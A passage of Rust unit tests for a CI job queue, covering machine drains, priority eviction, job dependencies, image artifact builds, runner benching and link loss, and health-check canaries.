        // P2 work goes first, and other work isn't held while the drain can't start
        let started = q.tick(101).starts;
        assert!(started.contains(&"p2".to_string()), "{started:?}");
        assert_eq!(
            q.row("t").unwrap().waiting.as_deref(),
            Some("behind priority 2 work")
        );
        q.submit(job("w2", Priority::P3, 64), 102);
        assert_eq!(q.tick(102).starts, vec!["w2".to_string()]);
        // the P2 result is in: the drain starts, new work waits, and the run waits for the machine to empty
        ran(&q, "p2", 110);
        q.submit(job("w3", Priority::P3, 64), 111);
        assert!(q.tick(111).starts.is_empty());
        assert_eq!(
            q.row("w3").unwrap().waiting.as_deref(),
            Some("local: the machine is draining")
        );
        assert_eq!(
            q.row("t").unwrap().waiting.as_deref(),
            Some("local: the machine is draining")
        );
        ran(&q, "w1", 120);
        ran(&q, "w2", 121);
        assert_eq!(q.tick(122).starts, vec!["t".to_string()]);
        assert!(
            q.tick(123).starts.is_empty(),
            "the machine is the run's while it runs"
        );
        ran(&q, "t", 130);
        assert_eq!(q.tick(131).starts, vec!["w3".to_string()]);
    }

    /// A queue whose machine admits four jobs at once, and a whole-machine timing run T pinned to MACHINE.
    fn drain_queue(dir: &std::path::Path) -> Arc<Queue> {
        Queue::new(QueueCfg {
            hub_id: "h".into(),
            exec_root: dir.to_path_buf(),
            local: LocalRunner::new(super::super::local::Admission::Fixed(4), dir),
            db: None,
            store: dir.join("runtime.db"),
        })
        .0
    }

    fn whole_run(machine: Machine) -> Submit {
        let mut t = job("t", Priority::P3, 64);
        t.spec.lane = forseti::Lane::Timing { pinned: None };
        t.place.machine = machine;
        t
    }

    // [D] pure (design §5.6, `forseti::drain_abandon`): a drain that hasn't emptied its machine within its bound is
    // given up, the run says so and admission there reopens; the drain starts again a bound later
    #[test]
    fn a_drain_that_cannot_finish_is_abandoned_and_says_so() {
        let dir = tempfile::tempdir().unwrap();
        let q = drain_queue(dir.path());
        q.submit(job("w1", Priority::P3, 64), 100);
        assert_eq!(q.tick(100).starts, vec!["w1".to_string()]);
        q.submit(whole_run(Machine::Local), 100);
        q.tick(100);
        assert_eq!(
            q.row("t").unwrap().waiting.as_deref(),
            Some("local: the machine is draining")
        );
        let gave_up = 100 + forseti::drain::DRAIN_ABANDON_S;
        q.submit(job("w2", Priority::P3, 64), gave_up);
        assert_eq!(
            q.tick(gave_up).starts,
            vec!["w2".to_string()],
            "admission reopens"
        );
        assert_eq!(
            q.row("t").unwrap().waiting.as_deref(),
            Some(
                "local: its machine didn't empty in 30 min: the drain gave up, and starts again in 30 min"
            )
        );
        let again = gave_up + forseti::drain::DRAIN_ABANDON_S;
        q.submit(job("w3", Priority::P3, 64), again);
        assert!(q.tick(again).starts.is_empty());
        assert_eq!(
            q.row("w3").unwrap().waiting.as_deref(),
            Some("local: the machine is draining")
        );
    }

    // [D] pure (design §5.6, `forseti::drain_may_evict_p5`): once a drain has gone its eviction time, running P5
    // restartable work on its machine is evicted for it, once each: here for the job layer to stop and start again,
    // on a runner requeued; other work runs on
    #[test]
    fn p5_upkeep_is_evicted_for_the_drain() {
        let dir = tempfile::tempdir().unwrap();
        let q = drain_queue(dir.path());
        q.submit(job("p5", Priority::P5, 64), 100);
        q.submit(job("w", Priority::P4, 64), 100);
        assert_eq!(q.tick(100).starts.len(), 2);
        q.submit(whole_run(Machine::Local), 100);
        assert!(q.tick(100).evict.is_empty());
        let late = 100 + forseti::drain::DRAIN_EVICT_P5_S;
        assert!(q.tick(late - 1).evict.is_empty(), "not before its time");
        assert_eq!(q.tick(late).evict, vec!["p5".to_string()]);
        assert!(q.tick(late + 1).evict.is_empty(), "once");
    }

    // [D] pure (a link fed by hand): the same on a runner: its P5 attempt is cancelled there and the job requeued,
    // saying why; its P4 work runs on
    #[test]
    fn p5_upkeep_on_a_runner_is_requeued_for_the_drain() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            for (id, p) in [("p5", Priority::P5), ("w", Priority::P4)] {
                let mut s = job(id, p, 64);
                s.place.machine = Machine::Runner("r1".into());
                q.submit(s, 100);
            }
            q.tick(100);
            for id in ["p5", "w"] {
                let r = current(&q, id);
                admitted(&q, "r1", &r, 64, 101);
                started(&q, "r1", &r, 102);
            }
            q.submit(whole_run(Machine::Runner("r1".into())), 103);
            q.tick(103);
            let late = 103 + forseti::drain::DRAIN_EVICT_P5_S;
            q.tick(late);
            let row = q.row("p5").unwrap();
            assert_eq!(row.machine, None, "{row:?}");
            assert!(
                row.waiting
                    .as_deref()
                    .is_some_and(|w| w.contains("evicted for a whole-machine run")),
                "{row:?}"
            );
            assert_eq!(q.row("w").unwrap().machine.as_deref(), Some("r1"));
        })
    }

    // [D] pure (design §5.2 item 2): a job waits for its needs as `needs`, holding no slot and no reservation; it is
    // placed once they pass
    #[test]
    fn a_consumer_waits_as_needs_and_holds_nothing() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        // the consumer first: on its own it would take the one slot
        q.submit(needing("use", Priority::P3, &["img"]), 100);
        q.submit(job("img", Priority::P3, 64), 101);
        let t = q.tick(102);
        assert_eq!(t.starts, vec!["img".to_string()]);
        let row = q.row("use").unwrap();
        assert_eq!(row.waiting.as_deref(), Some("waits for job img"), "{row:?}");
        assert!(!q.lock().local_running.contains_key("use"));
        q.ran_here("img", &json!({"verdict": "Pass", "wall_s": 5.0}), 110);
        q.release("img");
        assert_eq!(q.tick(111).starts, vec!["use".to_string()]);
    }

    // [D] pure: a P1 job lifts the job it needs to P1, queued or running, so eviction and order see the P1 behind it
    #[test]
    fn a_p1_consumer_lifts_its_need_to_p1() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.submit(job("img", Priority::P4, 64), 100);
        assert_eq!(q.tick(100).starts, vec!["img".to_string()]);
        q.submit(needing("use", Priority::P1, &["img"]), 101);
        q.tick(101);
        // what eviction reads: the running job's priority
        assert_eq!(q.lock().local_running["img"].priority, Priority::P1);
    }

    // [D] pure: a need that ends without passing ends its consumer, never run, as infra naming the need
    #[test]
    fn a_need_that_fails_ends_its_consumer_as_infra() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.submit(job("img", Priority::P3, 64), 100);
        q.tick(100);
        q.submit(needing("use", Priority::P3, &["img"]), 101);
        q.ran_here("img", &json!({"verdict": "Red", "wall_s": 5.0}), 110);
        q.release("img");
        let t = q.tick(111);
        assert!(t.starts.is_empty());
        let [Outcome::Done { id, result, .. }] = &t.outcomes[..] else {
            panic!("{:?}", t.outcomes)
        };
        assert_eq!(id, "use");
        assert_eq!(
            verdict_of(result),
            Some(forseti::Verdict::Infra("needed job img failed".into()))
        );
        assert!(q.row("use").is_none());
    }

    // [D] pure: a job may need only jobs the queue knows, and never one that waits on it
    #[test]
    fn a_cycle_is_refused_at_submit() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, true);
        q.submit(needing("b", Priority::P3, &["a"]), 100);
        let err = q
            .check_needs(&needing("a", Priority::P3, &["b"]).spec)
            .unwrap_err();
        assert!(err.message().contains("a → b → a"), "{err}");
        let err = q
            .check_needs(&needing("c", Priority::P3, &["nope"]).spec)
            .unwrap_err();
        assert!(err.message().contains("nope"), "{err}");
        assert!(
            q.check_needs(&needing("d", Priority::P3, &["b"]).spec)
                .is_ok()
        );
    }

    /// Consumer ID of project `p` in the tree `/w/tree`, running in the image artifact of key KEY (64 times the
    /// letter), which a tree build (`Containerfile`) makes; and its build job's id.
    fn image_consumer(id: &str, key: char) -> (Submit, String) {
        let k = forseti::ArtifactKey(key.to_string().repeat(64));
        let mut b = blank_spec("build");
        b.derived.build = Some(forseti::ArtifactBuild {
            kind: "image".into(),
            key: k.clone(),
            name: "ci".into(),
            steps: vec![],
            keep: None,
            image: Some(forseti::ImageBuild {
                containerfile: "Containerfile".into(),
                context: ".".into(),
                repo: "localhost/ci".into(),
                digest: None,
                index: None,
                allow: vec![],
            }),
        });
        let mut s = job(id, Priority::P3, 64);
        s.spec.project = ProjectId::from("p");
        s.spec.tree = PathBuf::from("/w/tree");
        s.spec.artifacts = vec![forseti::ArtifactUse {
            name: "ci".into(),
            kind: "image".into(),
            use_: "toolchain".into(),
            key: k.clone(),
            route: None,
            build: Some(Box::new(b)),
        }];
        let art = artifacts::job_id(&k, s.spec.role).0;
        (s, art)
    }

    fn pass(q: &Queue, id: &str, at: u64) {
        q.ran_here(id, &json!({"verdict": "Pass", "wall_s": 5.0}), at);
        q.release(id);
    }

    // [D] pure (the org hub's step 9, 2026-11-28: a toolchain's image build was admitted here, where nothing built it,
    // and every stage waited on it): with this machine alone, podman here and build-net granted to the project here,
    // the image is built here (the build job carries the consumer's tree), then its stage runs here
    #[test]
    fn this_machine_alone_builds_an_image_artifact_when_granted_then_runs_its_stage() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.set_local_podman(true);
        q.set_local_feature(&ProjectId::from("p"), Feature::BuildNet, true);
        let (s, art) = image_consumer("use", 'a');
        q.submit(s, 100);
        assert_eq!(q.tick(100).starts, vec![art.clone()]);
        assert_eq!(
            q.spec(&art).map(|s| s.tree),
            Some(PathBuf::from("/w/tree")),
            "the build reads the consumer's tree"
        );
        pass(&q, &art, 110);
        assert_eq!(q.tick(111).starts, vec!["use".to_string()]);
    }

    // [D] pure: with build-net not granted here, an image build never runs here: while its runner is away it waits
    // naming every machine (the grant here, the runner away), and goes to the runner once it is ready; its stage still
    // waits on it
    #[test]
    fn without_local_build_net_an_image_build_waits_then_goes_to_a_runner() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            q.set_local_podman(true);
            add(&q, "r1", 600);
            let (s, art) = image_consumer("use", 'b');
            q.submit(s, 100);
            assert!(
                q.tick(100).starts.is_empty(),
                "built here without build-net"
            );
            let w = q.row(&art).unwrap().waiting.unwrap_or_default();
            assert!(
                w.contains("build-net")
                    && w.contains("runner feature local build-net on")
                    && w.contains("r1: its runner can't be reached"),
                "{w}"
            );
            hello(&q, "r1", true, 101);
            ready(&q, "r1", 8000, &[], &[], 101);
            q.tick(102);
            assert_eq!(q.row(&art).unwrap().machine.as_deref(), Some("r1"));
            assert!(q.row("use").unwrap().machine.is_none());
        })
    }

    // [D] pure: an artifact job's id is fixed per key and role, so a rebuild after a failed build reuses it: entering it
    // clears the old end, and the rebuild's pass makes the artifact present here
    #[test]
    fn a_rebuild_under_the_same_id_has_no_old_end() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.set_local_podman(true);
        q.set_local_feature(&ProjectId::from("p"), Feature::BuildNet, true);
        let (s, art) = image_consumer("use1", 'd');
        q.submit(s, 100);
        q.tick(100);
        q.ran_here(&art, &json!({"verdict": "Red", "wall_s": 5.0}), 105);
        q.release(&art);
        q.tick(106);
        let (s, _) = image_consumer("use2", 'd');
        q.submit(s, 107);
        assert!(
            q.job(&art).is_some_and(|j| j.phase.ended().is_none()),
            "the old end is gone"
        );
        assert_eq!(q.tick(108).starts, vec![art.clone()]);
        pass(&q, &art, 110);
        let key = forseti::ArtifactKey("d".repeat(64));
        assert_eq!(
            q.lock().artifacts.present_on(&key).map(|(r, _)| r),
            Some(LOCAL.to_string())
        );
    }

    // [D] pure: an artifact stays on the machine that made it, so its stage runs there: one made on a runner keeps its
    // stage off this machine (it waits for the runner), one made here keeps it here
    #[test]
    fn a_stage_runs_where_its_artifact_is() {
        saman::block_on_current(async move {
            let (s, _) = image_consumer("use", 'e');
            let mut row = present(&"e".repeat(64), "image", "r1", 1 << 30);
            row.use_ = "toolchain".into();
            let (_d, q) = with_artifacts(vec![row]);
            add(&q, "r1", 600);
            q.submit(s, 100);
            assert!(q.tick(100).starts.is_empty(), "ran here without its image");
            let w = q.row("use").unwrap().waiting.unwrap_or_default();
            assert!(w.contains("r1"), "{w}");
            // made here: a ready runner with room does not take it while this machine is busy
            let (s, _) = image_consumer("use", 'f');
            let mut row = present(&"f".repeat(64), "image", LOCAL, 1 << 30);
            row.use_ = "toolchain".into();
            let (_d, q) = with_artifacts(vec![row]);
            q.adopt("xbusy", Priority::P1, 100);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit(s, 100);
            q.tick(100);
            assert_eq!(q.row("use").unwrap().machine, None);
        })
    }

    /// The end tick T told of job ID, as its result's text.
    fn end_of(t: &Ticked, id: &str) -> Option<String> {
        t.outcomes.iter().find_map(|o| match o {
            Outcome::Done { id: i, result, .. } if i == id => Some(result.to_string()),
            _ => None,
        })
    }

    // [D] pure (the org hub's step 9, again: a fixture copy in no registered project waited 30 minutes, its image build
    // refused here and kept off every runner): a job no machine can ever take ends at once, saying both why's; its
    // stage then ends naming the artifact
    #[test]
    fn a_job_no_machine_can_take_ends_at_once_saying_why() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            q.set_local_podman(true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let (mut s, art) = image_consumer("use", 'g');
            s.spec.project = ProjectId::default();
            s.place.unregistered = Some("its tree is in no registered project".into());
            q.submit(s, 100);
            let t = q.tick(100);
            let end = end_of(&t, &art).unwrap_or_default();
            assert!(
                end.contains("build-net") && end.contains("no registered project"),
                "the build ends at once, saying why: {end:?}"
            );
            let t = q.tick(101);
            let end = end_of(&t, "use").unwrap_or_default();
            assert!(
                end.contains("artifact image") && end.contains(&art),
                "the stage ends naming its artifact: {end:?}"
            );
        })
    }

    // [D] pure (the org hub's step 9, a fourth time: the node fixture's image build waited 40 minutes saying only "local:
    // not granted", its one runner benched): a job only the user can place (a grant here, an unbench there, a runner
    // added) ends at once, naming every machine with the command that ends its refusal
    #[test]
    fn a_job_only_a_grant_or_an_unbench_can_place_ends_at_once_saying_how() {
        saman::block_on_current(async move {
            // no runner at all
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            q.set_local_podman(true);
            let (s, art) = image_consumer("use", 'k');
            q.submit(s, 100);
            let end = end_of(&q.tick(100), &art).unwrap_or_default();
            assert!(
                end.contains("runner feature local build-net on") && end.contains("runner add"),
                "{end:?}"
            );
            // its one runner benched
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            q.set_local_podman(true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.lock().runners.get_mut("r1").unwrap().state =
                RunnerState::Benched("infra: setup".into());
            let (s, art) = image_consumer("use", 'm');
            q.submit(s, 101);
            let end = end_of(&q.tick(101), &art).unwrap_or_default();
            assert!(
                end.contains("runner feature local build-net on")
                    && end.contains("r1: benched (`ratatoskr runner unbench r1`)"),
                "{end:?}"
            );
        })
    }

    /// The machines job ID's wait names, from the job store's reason (none: it doesn't wait on machines).
    fn waits_on(q: &Queue, id: &str) -> Option<BTreeSet<String>> {
        match q.job(id)?.phase {
            super::super::job::Phase::Ready {
                why: super::super::job::Why::Machines(each),
                ..
            } => Some(each.into_iter().map(|r| r.machine).collect()),
            _ => None,
        }
    }

    // [D] pure (review finding 3: a wait could name only this machine, or a runner long gone): a wait is the job
    // store's reason, every machine with its refusal; a runner removed leaves it at the next tick
    #[test]
    fn a_wait_names_every_machine_and_drops_a_removed_runner() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            add(&q, "r2", 600);
            q.submit(job("xw", Priority::P3, 64), 100);
            q.tick(100);
            let all: BTreeSet<String> = ["local", "r1", "r2"].map(String::from).into();
            assert_eq!(waits_on(&q, "xw"), Some(all));
            q.remove_runner("r2").unwrap();
            q.tick(101);
            let left: BTreeSet<String> = ["local", "r1"].map(String::from).into();
            assert_eq!(waits_on(&q, "xw"), Some(left));
        })
    }

    // [D] pure (review finding 5: `jobs stop` on a queue-made build already on a runner answered "no job"): the stop
    // of a job offered to a runner answers Stopping, its cancel sent there
    #[test]
    fn a_stop_of_a_build_offered_to_a_runner_answers_stopping() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            q.set_local_podman(true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let (s, art) = image_consumer("use", 'n');
            q.submit(s, 101);
            q.tick(101);
            assert_eq!(q.row(&art).unwrap().machine.as_deref(), Some("r1"));
            let p = q.stop(&art, "you", 102);
            assert!(
                matches!(p, Ok(super::super::job::Phase::Stopping { .. })),
                "{p:?}"
            );
        })
    }

    // [D] pure (review finding 11: "no machine can take it" ended a job only when this machine refused it too): a job
    // pinned to a benched runner ends at once with the unbench, though this machine has room
    #[test]
    fn a_job_pinned_to_a_benched_runner_ends_at_once() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.lock().runners.get_mut("r1").unwrap().state =
                RunnerState::Benched("infra: setup".into());
            let mut s = job("xpin", Priority::P3, 64);
            s.place.machine = Machine::Runner("r1".into());
            s.place.by_user = true;
            q.submit(s, 101);
            let end = end_of(&q.tick(101), "xpin").unwrap_or_default();
            assert!(end.contains("runner unbench r1"), "{end:?}");
        })
    }

    // [D] pure (step 9 rows v8: `--out` held no stage log, and a stage boxed out said `fail`): a finished check's
    // state names each stage's log and how it ended
    #[test]
    fn a_finished_checks_stages_name_their_log_and_their_end() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.submit(job("x1", Priority::P3, 64), 100);
        assert_eq!(q.tick(100).starts, vec!["x1".to_string()]);
        q.open_check(
            super::super::checks::CheckRec {
                check: "c1".into(),
                project: "p".into(),
                tree: "t".into(),
                commit: None,
                worktree: None,
                tag: None,
                role: Default::default(),
                stages: vec![super::super::checks::StageRec {
                    stage: "test".into(),
                    job: "x1".into(),
                }],
                artifacts: vec![],
            },
            BTreeMap::new(),
        );
        std::fs::create_dir_all(dir.path().join("x1")).unwrap();
        crate::fsio::write(dir.path().join("x1/log"), "boxed out\n").unwrap();
        q.ran_here("x1", &json!({"verdict": "Timeout", "wall_s": 3.0}), 104);
        q.release("x1");
        q.take_check_ends();
        let s = q.check_state("c1").expect("the check");
        let stage = &s.stages[0];
        assert!(stage.log.is_some(), "{stage:?}");
        assert!(stage.state.contains("timeout"), "{stage:?}");
    }

    // [D] pure (the org hub's step 9, a third time: the rust fixture's lint, a light stage, waited 20 minutes "its
    // artifact rust-image is on desktop, not here" with the desktop idle): a stage whose artifact was made on a runner goes
    // to that runner whatever its class, though the project sends only heavy jobs and the runner accepts only heavy ones
    #[test]
    fn a_light_stage_goes_to_the_runner_its_artifact_is_on() {
        saman::block_on_current(async move {
            let (mut s, _) = image_consumer("lint", 'h');
            s.spec.weight = forseti::Weight::Light;
            s.place.send = SendMode::Heavy;
            let mut row = present(&"h".repeat(64), "image", "r1", 1 << 30);
            row.use_ = "toolchain".into();
            let (_d, q) = with_artifacts(vec![row]);
            q.add_runner(
                RemoteRunner {
                    accept: Accept::Heavy,
                    ..remote("r1", 600)
                },
                Session::start("r1", idle(), q.route(), q.link_events()),
            );
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit(s, 100);
            q.tick(101);
            let row = q.row("lint").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r1"), "{:?}", row.waiting);
        })
    }

    // [D] pure: a stage whose artifact was made on a runner that is gone can run nowhere (no artifact moves): it ends at
    // once, saying so, instead of waiting for a runner that never comes back
    #[test]
    fn a_stage_whose_artifacts_runner_is_gone_ends_at_once() {
        let (s, _) = image_consumer("use", 'i');
        let mut row = present(&"i".repeat(64), "image", "gone", 1 << 30);
        row.use_ = "toolchain".into();
        let (_d, q) = with_artifacts(vec![row]);
        q.submit(s, 100);
        let t = q.tick(100);
        let end = end_of(&t, "use").unwrap_or_default();
        assert!(
            end.contains("gone") && end.contains("ci"),
            "it ends at once, saying why: {end:?}"
        );
    }

    use super::super::transport::{Channel, Channels, LinkError, Login, Transport};

    fn idle() -> Channels {
        let c = || Channel::new(Box::new(tokio::io::sink()), Box::new(tokio::io::empty()));
        Channels {
            control: c(),
            bulk_in: c(),
            bulk_out: c(),
        }
    }

    const IMG: &str = "img@sha256:aa";

    /// A queue whose job store is `DIR/runtime.db` (its other tables on DB, or none), whose one local slot a job holds
    /// when BUSY.
    fn test_queue(
        dir: &std::path::Path,
        db: Option<urdr::Handle>,
        busy: bool,
    ) -> (Arc<Queue>, mpsc::UnboundedReceiver<LinkEvent>) {
        let (q, rx) = Queue::new(QueueCfg {
            hub_id: "h".into(),
            exec_root: dir.to_path_buf(),
            local: LocalRunner::new(super::super::local::Admission::Fixed(1), dir),
            db,
            store: dir.join("runtime.db"),
        });
        if busy {
            q.adopt("xbusy", Priority::P1, 100);
        }
        (q, rx)
    }

    fn remote(name: &str, grace_s: u64) -> RemoteRunner {
        RemoteRunner {
            os: Default::default(),
            arch: "x86_64".into(),
            name: name.into(),
            trust: RunnerTrust::Mine,
            accept: Accept::All,
            grace_s,
            image: Some(IMG.into()),
        }
    }

    /// Runner NAME on a link that is fed by hand (what it is sent goes nowhere).
    fn add(q: &Arc<Queue>, name: &str, grace_s: u64) {
        q.add_runner(
            remote(name, grace_s),
            Session::start(name, idle(), q.route(), q.link_events()),
        );
    }

    fn frame(q: &Queue, runner: &str, f: Frame, now: u64) -> Vec<Outcome> {
        q.on_link(
            LinkEvent::Frame {
                runner: runner.into(),
                frame: f,
            },
            now,
        )
    }

    fn hello(q: &Queue, runner: &str, linger: bool, now: u64) {
        let f = Frame::HelloOk {
            version: PROTO_VERSION,
            bundle: String::new(),
            hub_id: "h".into(),
            runner_id: String::new(),
            boot_id: String::new(),
            linger,
            attempts: vec![],
            missing: vec![],
        };
        frame(q, runner, f, now);
    }

    fn ready(q: &Queue, runner: &str, free_mib: i64, slots: &[String], images: &[&str], now: u64) {
        let f = Frame::Ready {
            free_mib,
            mem_available_mib: 7000,
            free_cpu: 8.0,
            psi: Default::default(),
            running: vec![],
            slots: slots.to_vec(),
            images: images.iter().map(|i| i.to_string()).collect(),
            on_battery: false,
        };
        frame(q, runner, f, now);
    }

    /// Job ID (its command `make ID`, so each job has its own history key) of priority OWN needing MEM_MIN MiB; any
    /// job may leave this machine.
    fn job(id: &str, own: Priority, mem_min: u64) -> Submit {
        let mut spec = blank_spec(id);
        spec.command = vec!["make".into(), id.into()];
        spec.mem_mib = Range {
            min: mem_min,
            max: mem_min.max(4096),
        };
        Submit {
            id: id.into(),
            session: Some("s1".into()),
            own,
            spec,
            place: Placement {
                send: SendMode::All,
                image: Some(IMG.into()),
                ..Placement::default()
            },
            pending: Value::Null,
            inputs: None,
        }
    }

    fn current(q: &Queue, id: &str) -> JobRef {
        let st = q.lock();
        let (attempt, a) = st.attempts.current(id).expect("an attempt");
        JobRef {
            job: id.into(),
            attempt,
            nonce: a.nonce,
        }
    }

    fn admitted(q: &Queue, runner: &str, r: &JobRef, reserve_mib: u64, now: u64) {
        let grant = forseti::Grant {
            cores: 1,
            mem_cap_mib: reserve_mib,
            reserve_mib,
        };
        frame(
            q,
            runner,
            Frame::Admit {
                r: r.clone(),
                grant,
            },
            now,
        );
    }

    fn started(q: &Queue, runner: &str, r: &JobRef, now: u64) {
        let f = Frame::Started {
            r: r.clone(),
            unit: "u".into(),
            at: now,
        };
        frame(q, runner, f, now);
    }

    fn lost(q: &Queue, runner: &str, now: u64) -> Vec<Outcome> {
        q.on_link(
            LinkEvent::Lost {
                runner: runner.into(),
                why: "test".into(),
            },
            now,
        )
    }

    /// The canary of runner NAME's health check now, if it has one.
    fn canary_of(q: &Queue, name: &str) -> Option<String> {
        q.lock().runners[name].check.as_ref()?.canary.clone()
    }

    // [D] pure (links fed by hand; the org hub, 2026-11-28 06:22): a link lost while the health check's canary runs is
    // no verdict on the runner: the check is dropped, never a strike or a bench, and a fresh one starts on the new
    // link, whose pass returns the runner checked with no strikes
    #[test]
    fn a_link_lost_during_the_check_abandons_it_and_the_next_passes() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.check_now("r1");
            q.tick(100);
            let first = canary_of(&q, "r1").expect("the check's canary is offered");
            let a = current(&q, &first);
            admitted(&q, "r1", &a, 256, 101);
            started(&q, "r1", &a, 101);
            lost(&q, "r1", 105);
            // the redial: a new link a few seconds later
            hello(&q, "r1", true, 110);
            ready(&q, "r1", 8000, &[], &[], 110);
            q.tick(110);
            let second = canary_of(&q, "r1").unwrap_or_default();
            assert_ne!(second, first, "a fresh check on the new link");
            let probe = Frame::ProbeResult {
                facts: Some(sleipnir::proto::Facts {
                    disk_free_gb: 100,
                    ..Default::default()
                }),
                missing: vec![],
                limits: None,
                features: vec![],
                mem_available_mib: 8192,
            };
            frame(&q, "r1", probe, 111);
            q.on_link(
                LinkEvent::Clock {
                    runner: "r1".into(),
                    skew: health::Skew {
                        ms: 0,
                        within_ms: 5,
                    },
                },
                111,
            );
            if !second.is_empty() {
                let b = current(&q, &second);
                admitted(&q, "r1", &b, 256, 111);
                started(&q, "r1", &b, 111);
                frame(
                    &q,
                    "r1",
                    Frame::Finished {
                        r: b,
                        result: json!({"verdict": "Pass"}),
                    },
                    112,
                );
            }
            // judged by now, the old check too had it stayed (its wait is over)
            q.tick(112 + health::CHECK_WAIT_S);
            let r1 = q.runner("r1").unwrap();
            assert_eq!((r1.strikes, r1.state.as_str()), (0, "ready"), "{r1:?}");
            assert!(
                r1.checked.is_some(),
                "the check on the new link passed: {r1:?}"
            );
        })
    }

    // [D] pure (a link fed by hand, runtime.db in a folder): once its runner says `started`, the attempt is kept
    // `running` in runtime.db, not `offered`
    #[test]
    fn a_started_attempt_is_kept_running_in_runtime_db() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (_store, db) = crate::runtime_db::open(dir.path()).unwrap();
            let (q, _rx) = test_queue(dir.path(), Some(db.clone()), true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            q.submit(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let r = current(&q, "x1");
            admitted(&q, "r1", &r, 64, 101);
            started(&q, "r1", &r, 102);
            q.flush().await;
            let state: String = db
                .read(|c| {
                    Ok(c.query_row(
                        "select json_extract(body, '$.state.state') from attempt where job = 'x1' and n = 1",
                        [],
                        |r| r.get(0),
                    )?)
                })
                .await
                .unwrap();
            assert_eq!(state, "running");
        })
    }

    // [D] pure (a link fed by hand): a `hello` without linger says the runner's jobs end with its link, so a lost link
    // requeues its attempt at once; a later `hello` with linger gives the registry's grace back, and the next lost
    // link only detaches the attempt
    #[test]
    fn a_hello_without_linger_ends_its_attempts_with_the_link() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", false, 100);
            q.submit(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let r = current(&q, "x1");
            started(&q, "r1", &r, 101);
            lost(&q, "r1", 110);
            let row = q.row("x1").unwrap();
            assert_eq!(row.machine, None, "{row:?}");
            assert_eq!(
                row.waiting.as_deref(),
                Some("back in the queue: its runner was lost")
            );
            assert!(q.set_session(
                "r1",
                Session::start("r1", idle(), q.route(), q.link_events())
            ));
            hello(&q, "r1", true, 120);
            q.tick(120);
            let r = current(&q, "x1");
            assert_eq!(r.attempt, 2);
            started(&q, "r1", &r, 121);
            lost(&q, "r1", 130);
            let row = q.row("x1").unwrap();
            assert_eq!(
                (row.machine.as_deref(), row.attempt),
                (Some("r1"), Some(2)),
                "{row:?}"
            );
            let st = q.lock();
            let a = st.attempts.attempt("x1", 2).unwrap();
            assert!(
                matches!(a.state, attempts::AttemptState::Detached { .. }),
                "{a:?}"
            );
        })
    }

    /// A Mac runner `m1` running a job, whose last `ready` said ON_BATTERY; then its link is lost.
    fn mac_goes_quiet(on_battery: bool) -> (tempfile::TempDir, Arc<Queue>) {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, true);
        q.add_runner(
            RemoteRunner {
                os: Os::Macos,
                image: None,
                ..remote("m1", 600)
            },
            Session::start("m1", idle(), q.route(), q.link_events()),
        );
        hello(&q, "m1", true, 100);
        let f = Frame::Ready {
            free_mib: 8192,
            mem_available_mib: 8192,
            free_cpu: 8.0,
            psi: Default::default(),
            running: vec![],
            slots: vec![],
            images: vec![],
            on_battery,
        };
        frame(&q, "m1", f, 100);
        let mut s = job("x1", Priority::P3, 64);
        s.spec.os = Os::Macos;
        s.place.image = None;
        q.submit(s, 100);
        q.tick(100);
        let r = current(&q, "x1");
        started(&q, "m1", &r, 101);
        lost(&q, "m1", 110);
        (dir, q)
    }

    // [D] pure: a Mac job needing a Homebrew package or a toolchain no Mac runner has waits, and its reason is the
    // user's line to fix it (the runner user never installs into Homebrew) and the check that installs the toolchain
    #[test]
    fn a_job_needing_a_missing_package_waits_with_the_install_line() {
